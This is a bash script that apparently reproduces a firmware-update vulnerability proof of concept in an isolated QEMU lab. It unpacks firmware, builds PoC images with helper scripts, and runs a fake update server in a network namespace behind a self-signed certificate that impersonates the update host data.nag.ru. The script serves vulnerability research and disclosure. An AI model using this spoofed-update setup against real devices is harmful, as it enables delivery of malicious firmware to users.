#!/usr/bin/env bash
# Full reproduction on the analysis host (x86_64, QEMU 10.2, conda env "iotverify", cpio, openssl, node).
#   1. unpack the firmware            2. build the PoC images (vendor fwtool under qemu-aarch64)
#   3. build the VM inputs            4. boot the vendor rootfs full-system and run the guest PoC
#   5. collect host-side evidence and render the screenshots
# Usage: reproduce.sh <firmware.bin> <report_dir> <scratch_dir>
# Only <scratch_dir> is written besides <report_dir>/image; delete <scratch_dir> afterwards.
set -euo pipefail
FW="$1"; RD="$2"; W="$3"; S="$(cd "$(dirname "$0")" && pwd)"
export PATH=$HOME/.conda/envs/iotverify/bin:$HOME/.local/go/bin:$PATH
mkdir -p "$W/debian" "$W/tmp" "$W/lab"
bash "$S/unpack.sh" "$W" "$FW"
bash "$S/craft.sh" "$W"
# Debian bookworm arm64 netboot kernel 6.1.0-50-arm64 (vendor kernel lacks virtio/PL011 console)
u=https://deb.debian.org/debian/dists/bookworm/main/installer-arm64/current/images/netboot/debian-installer/arm64
curl -q -fLsS --retry 2 "$u/linux" -o "$W/debian/linux"; curl -q -fLsS --retry 2 "$u/initrd.gz" -o "$W/debian/initrd.gz"
echo "84b9c190bb4589c4a9527e3191fec051f9f115e88f0a3e8afae96ba0dfb4dfef  $W/debian/linux" | sha256sum -c
echo "3b451f2098ae2e3ccf76b618ba742184d795393c25d6b229130ab106bc33ffa5  $W/debian/initrd.gz" | sha256sum -c
openssl req -x509 -newkey rsa:2048 -nodes -keyout "$W/attacker.key" -out "$W/attacker.pem" -days 2 \
	-subj "/CN=data.nag.ru/O=ATTACKER-UPDATE-SERVER" 2>/dev/null
cp "$S"/*.sh "$S"/*.py "$W/lab/"
cp "$FW" "$W/orig.fw"
bash "$S/build.sh" "$W" "$S" "$FW"
# fake update server + VM in a private network namespace (one VM at a time; the driver terminates it)
unshare -Urn python3 "$S/run_vm.py" "$W" "$W/run"
python3 "$S/host_evidence.py" "$W" "$RD/poc/emu/evidence"
python3 "$S/shots_emu.py" "$W" "$RD" "$W/run"
pgrep -a qemu-system | grep -c B15-13-poc || echo "no B15-13 VM left running"
